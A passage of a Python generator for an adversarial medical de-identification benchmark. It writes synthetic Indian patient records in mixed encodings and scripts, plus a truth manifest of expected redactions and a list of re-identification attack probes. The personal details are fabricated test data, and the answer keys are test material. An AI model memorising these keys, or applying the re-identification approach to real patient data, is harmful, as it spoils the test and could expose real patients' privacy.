    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/homonym_twins_and_rare_k1.csv",
        buf.getvalue().encode("utf-8"),
        {
            "format": "csv",
            "encoding": "utf-8",
            "category": "homonym_false_merge_and_k1_reid_trap",
            "expect": "sanitize",
            "track3_objectives": ["The Fragmented Identity Trap", "The Re-identification Trap", "Clinical Integrity Trap"],
            "attacks_tested": ["A2/A3", "A4", "A5"],
            "traps": ["homonym_same_name_age_village_different_relative", "k1_rare_disease_88yo_9day_stay"],
            "canaries": ["Sunita Devi", "Ramesh Yadav", "Mahesh Verma", "Shanti Devi", "Hariram", "Kamlapur Khurd", "SNJ/26/100001", "JJH-0088112", "SNJ/26/100099"],
            "must_keep": ["A90 Dengue fever", "J06.9 Acute URI"],
            "linkage_rules": {"must_not_merge": [["row:0", "row:1"]]},
        },
    )

    # 4. Legacy encodings: UTF-16BE with BOM & TRUE Windows-1252 non-UTF-8 bytes (0x93, 0x94, 0x96, 0x97, 0x80, 0xb0)
    utf16be_tsv = (
        "UHID\tName\tAge\tPhone\tNotes\r\n"
        "ADV-ENC-01\tKamlesh Chauhan\t54\t9822334455\tC/O fever x 4 days\r\n"
    ).encode("utf-16-be")
    utf16be_with_bom = b"\xfe\xff" + utf16be_tsv
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/legacy_utf16be.tsv",
        utf16be_with_bom,
        {
            "format": "tsv",
            "encoding": "utf-16-be",
            "category": "encoding_utf16be_bom",
            "expect": "sanitize",
            "track3_objectives": ["Ingestion", "Output Quality & Validity"],
            "attacks_tested": ["A1"],
            "traps": ["utf16be_bom", "crlf_line_endings", "output_must_be_utf8"],
            "canaries": ["Kamlesh Chauhan", "9822334455", "ADV-ENC-01"],
            "must_keep": ["C/O fever x 4 days"],
        },
    )

    # AUDIT FIX: Use true Unicode punctuation (\u2013, \u201c, \u201d, \u20ac, \u2014, \u00b0) encoded strictly as cp1252
    # so the resulting file genuinely contains non-UTF-8 bytes 0x96, 0x93, 0x94, 0x80, 0x97, 0xb0!
    cp1252_text = (
        "LEGACY EXPORT \u2013 CLINIC NOTE\r\n"
        "Patient: \u201cBhavna Saxena\u201d, Age 36/F, Mob 9899887766\r\n"
        "Fee: \u20ac 500 \u2014 Temp 101.4\u00b0F, BP 118/76, SpO2 99%\r\n"
    ).encode("cp1252")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/legacy_cp1252_smartquotes.txt",
        cp1252_text,
        {
            "format": "text",
            "encoding": "cp1252",
            "category": "encoding_cp1252_non_utf8",
            "expect": "sanitize",
            "track3_objectives": ["Ingestion", "Output Quality & Validity"],
            "attacks_tested": ["A1"],
            "traps": ["true_cp1252_bytes_0x93_0x94_0x96_0x97_0x80_0xb0", "fails_strict_utf8_decode"],
            "canaries": ["Bhavna Saxena", "9899887766"],
            "must_keep": ["BP 118/76", "SpO2 99%"],
        },
    )

    # 5. Cross-script & Unseen "Chaos" Schema Linkage Chain (3 files for the SAME patient + 1 ambiguous record)
    # Patient: Pradeep Kumar Verma (DOB 1978-06-15, S/o Harishankar Verma, Phone +91 98390 44112, ABHA 14-8821-3344-9901, PAN BPVPV4412K, PMJAY-UP-778812)
    # File 5a: Unseen CSV column headers (chaos schema) + PMJAY/PAN/ABHA
    buf_chaos = io.StringIO()
    wc = csv.writer(buf_chaos)
    wc.writerow(["Ref_ID_Hosp", "Roogi_Full_Title", "Linga", "Janm_Tithi", "Pita_Pati", "Pata_Gram", "Zila", "PinCode", "Mobile_Primary", "ABHA_ID", "PAN_No", "Bima_ID", "Visit_Date_MDY", "Dx_ICD"])
    wc.writerow([
        "BHU/OPD/2026/00412",
        "Verma, Pradeep Kumar",
        "M",
        "06/15/1978",
        "S/o Harishankar Verma",
        "H.No. 19, Mohalla Civil Lines, Vill. Rampur Khurd",
        "Barabanki",
        "225001",
        "+91 98390 44112",
        "14-8821-3344-9901",
        "BPVPV4412K",
        "PMJAY-UP-778812",
        "02/10/2026",
        "E11.9 Type 2 diabetes mellitus",
    ])
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/chaos_unseen_schema_reg.csv",
        buf_chaos.getvalue().encode("utf-8-sig"),
        {
            "format": "csv",
            "encoding": "utf-8-sig",
            "category": "chaos_unseen_schema_and_cross_script_chain",
            "expect": "sanitize",
            "track3_objectives": ["No Hardcoding", "The Language Trap", "The Fragmented Identity Trap"],
            "attacks_tested": ["A1", "A2/A3", "A4", "A6", "A7"],
            "traps": ["unseen_hindi_latin_column_names", "utf8_bom", "mdy_date", "surname_first_name", "abha_pan_pmjay_ids"],
            "canaries": ["BHU/OPD/2026/00412", "Pradeep Kumar", "Harishankar Verma", "Rampur Khurd", "98390 44112", "14-8821-3344-9901", "BPVPV4412K", "PMJAY-UP-778812"],
            "must_keep": ["E11.9 Type 2 diabetes mellitus"],
            "linkage_group": "CHAIN_PRADEEP_VERMA",
        },
    )

    # File 5b: Devanagari Hindi prescription for the SAME patient (12 days later -> interval must stay 12 days!)
    deva_rx = (
        "विवेकानंद जिला अस्पताल — ओपीडी पर्चा\n"
        "मरीज़ का नाम: प्रदीप कुमार वर्मा   उम्र: 47 वर्ष / पु०\n"
        "पिता: हरिशंकर वर्मा   ग्राम: रामपुर खुर्द, बाराबंकी\n"
        "मोबाइल: 09839044112   दिनांक: 22/02/2026\n"
        "शिकायत: 5 दिन से चक्कर और कमज़ोरी।\n"
        "Rx:\n"
        "1. Tab Metformin 500mg 1-0-1 x 30 days\n"
        "2. Tab Glimepiride 2mg 1-0-0 x 30 days\n"
        "Dr. Alok Tripathi (MBBS, MD)\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/chaos_deva_rx_pradeep.txt",
        deva_rx,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "cross_script_devanagari_linkage",
            "expect": "sanitize",
            "track3_objectives": ["The Language Trap", "The Fragmented Identity Trap", "Clinical Integrity Trap"],
            "attacks_tested": ["A1", "A4", "A5"],
            "traps": ["devanagari_name_and_relative", "leading_zero_phone", "12_day_cross_file_interval", "pii_in_filename"],
            "canaries": ["प्रदीप कुमार वर्मा", "हरिशंकर वर्मा", "रामपुर खुर्द", "09839044112", "pradeep"],
            "must_keep": ["Metformin 500mg", "1-0-1", "Glimepiride 2mg", "1-0-0", "Dr. Alok Tripathi"],
            "linkage_group": "CHAIN_PRADEEP_VERMA",
        },
    )

    # File 5c: Hinglish nursing note with phonetic variant ("Pardeep sahab" + "S/o Hari Shankar")
    hinglish_note = (
        "WARD ROUND NOTE - 25/02/2026\n"
        "Pardeep Verma sahab (47/M, S/o Hari Shankar Verma, Vill Rampur Khurd) ka FBS 184 mg/dL, BP 138/86.\n"
        "Patient ko insulin chart samjha diya gaya. K/C/O Type 2 DM x 6 yrs.\n"
        "Seen by Dr. Alok Tripathi.\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/chaos_hinglish_note.txt",
        hinglish_note,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "cross_script_hinglish_phonetic_linkage",
            "expect": "sanitize",
            "track3_objectives": ["The Language Trap", "The Fragmented Identity Trap", "Clinical Integrity Trap"],
            "attacks_tested": ["A1", "A4", "A5"],
            "traps": ["phonetic_variant_pardeep_vs_pradeep", "honorific_sahab", "spaced_relative_hari_shankar", "3_day_interval_from_rx"],
            "canaries": ["Pardeep Verma", "Hari Shankar Verma", "Rampur Khurd"],
            "must_keep": ["FBS 184 mg/dL", "BP 138/86", "Type 2 DM", "Dr. Alok Tripathi"],
            "linkage_group": "CHAIN_PRADEEP_VERMA",
        },
    )

    # 6. Ambiguous link note (weak evidence -> MUST emit "patient": null in records.jsonl, never guess!)
    ambig_note = (
        "TRIAGE SLIP - 14/03/2026\n"
        "Sunita ji, ~47/F, Sitapur. C/O mild fever x 2 days. BP 116/74, Temp 99.4 F.\n"
        "Tab Paracetamol 650mg SOS advised.\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/ambiguous_unlinked_triage.txt",
        ambig_note,
        {
            "format": "text",
            "encoding": "utf-8",
            "category": "ambiguous_link_must_be_null",
            "expect": "sanitize",
            "track3_objectives": ["The Fragmented Identity Trap"],
            "attacks_tested": ["A1"],
            "traps": ["ambiguous_given_name_matches_homonym_twins", "must_emit_patient_null"],
            "canaries": ["Sunita"],
            "must_keep": ["C/O mild fever", "BP 116/74", "Temp 99.4 F", "Paracetamol 650mg"],
            "expected_link": "ambiguous_null",
        },
    )

    # 7. Pure clinical non-PII reference file (Over-redaction / Token Retention probe matching dev/input/clean/)
    clean_ref = (
        "HOSPITAL CLINICAL PROTOCOL & EPONYM REFERENCE (NO PATIENT DATA)\n"
        "1. Eponymous Conditions (DO NOT REDACT AS PERSON NAMES):\n"
        "   - Parkinson's disease (G20), Addison's disease (E27.1), Graves' disease (E05.0)\n"
        "   - Crohn's disease (K50.9), Bell's palsy (G51.0), Cushing's syndrome (E24.9)\n"
        "   - Hodgkin's lymphoma (C81.9), Kawasaki disease (M30.3), Guillain-Barre syndrome (G61.0)\n"
        "2. Standard Lab Ranges (DO NOT REDACT AS AGES OR PHONES):\n"
        "   - Random Blood Sugar: 70-140 mg/dL | Total WBC: 4000-11000 /uL | Platelets: 150000-450000 /uL\n"
        "3. Standard Dosing Schedules (DO NOT REDACT AS DATES OR IDS):\n"
        "   - Tab Dolo 650mg 1-1-1 x 5 days | Tab Azithromycin 500mg 1-0-0 x 3 days\n"
        "   - Inj Ceftriaxone 1g IV BD x 7 days | Tab Ramipril 5mg 0-0-1 x 30 days\n"
    ).encode("utf-8")
    write_bytes_and_record(
        manifest,
        "privacy_nlp_loopholes/clean_clinical_reference.txt",
        clean_ref,
        {
            "format": "text",
            "encoding": "utf-8",
            "clean": True,
            "category": "clean_over_redaction_probe",
            "expect": "sanitize",
            "track3_objectives": ["The Meaning Trap", "Clinical Integrity Trap"],
            "attacks_tested": [],
            "traps": ["zero_pii_file", "9_eponymous_diseases", "lab_ranges_vs_ages", "doses_vs_ids"],
            "canaries": [],
            "must_keep": [
                "Parkinson's disease", "Addison's disease", "Graves' disease",
                "Crohn's disease", "Bell's palsy", "Cushing's syndrome",
                "Hodgkin's lymphoma", "Kawasaki disease", "Guillain-Barre syndrome",
                "70-140 mg/dL", "4000-11000 /uL", "150000-450000 /uL",
                "Dolo 650mg 1-1-1", "Azithromycin 500mg 1-0-0", "Ceftriaxone 1g IV BD", "Ramipril 5mg 0-0-1",
            ],
        },
    )


def build_attacker_probe() -> None:
    probes = [
        {"target": "Shanti Devi", "age": 88, "sex": "F", "village": "Kamlapur Khurd", "district": "Sitapur", "stay_days": 9, "rare_dx": "Gaucher disease", "attack": "A5_targeted_rare_k1"},
        {"target": "Sunita Devi (Twin A)", "age": 47, "sex": "F", "relative": "Ramesh Yadav", "village": "Mohanganj", "district": "Sitapur", "attack": "A4_homonym_separation"},
        {"target": "Sunita Devi (Twin B)", "age": 47, "sex": "F", "relative": "Mahesh Verma", "village": "Mohanganj", "district": "Sitapur", "attack": "A4_homonym_separation"},
        {"target": "Pradeep Kumar Verma", "age": 47, "sex": "M", "relative": "Harishankar Verma", "village": "Rampur Khurd", "district": "Barabanki", "visit_dates": ["2026-02-10", "2026-02-22", "2026-02-25"], "intervals_days": [12, 3], "attack": "A4_cross_script_A5_interval"},
        {"target": "Rekha Devi", "age": 46, "sex": "F", "relative": "Shyam Lal", "stay_days": 8, "uhid": "KGMU/26/099412", "attack": "A1_fhir_channels_A5_stay"},
        {"target": "Rajesh Verma (Patient vs Dr)", "age": 47, "sex": "M", "uhid": "JJH-0099881", "district": "Sitapur", "attack": "A1_doctor_patient_collision"},
    ]
    p = BASE_DIR / "attacker_probe.jsonl"
    p.write_text("\n".join(json.dumps(x, ensure_ascii=False) for x in probes) + "\n", encoding="utf-8")


def main() -> None:
    # Clean stale generated files before regenerating
    if INPUT_DIR.exists():
        for p in sorted(INPUT_DIR.rglob("*"), reverse=True):
            if p.is_file():
                p.unlink()
    ensure_dir(INPUT_DIR)

    manifest = []
    build_security_overflow(manifest)
    build_integer_boundaries(manifest)
    build_sanitization_injections(manifest)
    build_privacy_nlp_loopholes(manifest)
    build_attacker_probe()

    manifest_path = BASE_DIR / "truth_manifest.json"
    manifest_path.write_text(json.dumps({
        "schema": "secret-wards-adversarial/2",
        "file_count": len(manifest),
        "files": manifest,
    }, indent=2, ensure_ascii=False), encoding="utf-8")
    print(f"Generated {len(manifest)} adversarial test files in {INPUT_DIR}")


if __name__ == "__main__":
    main()
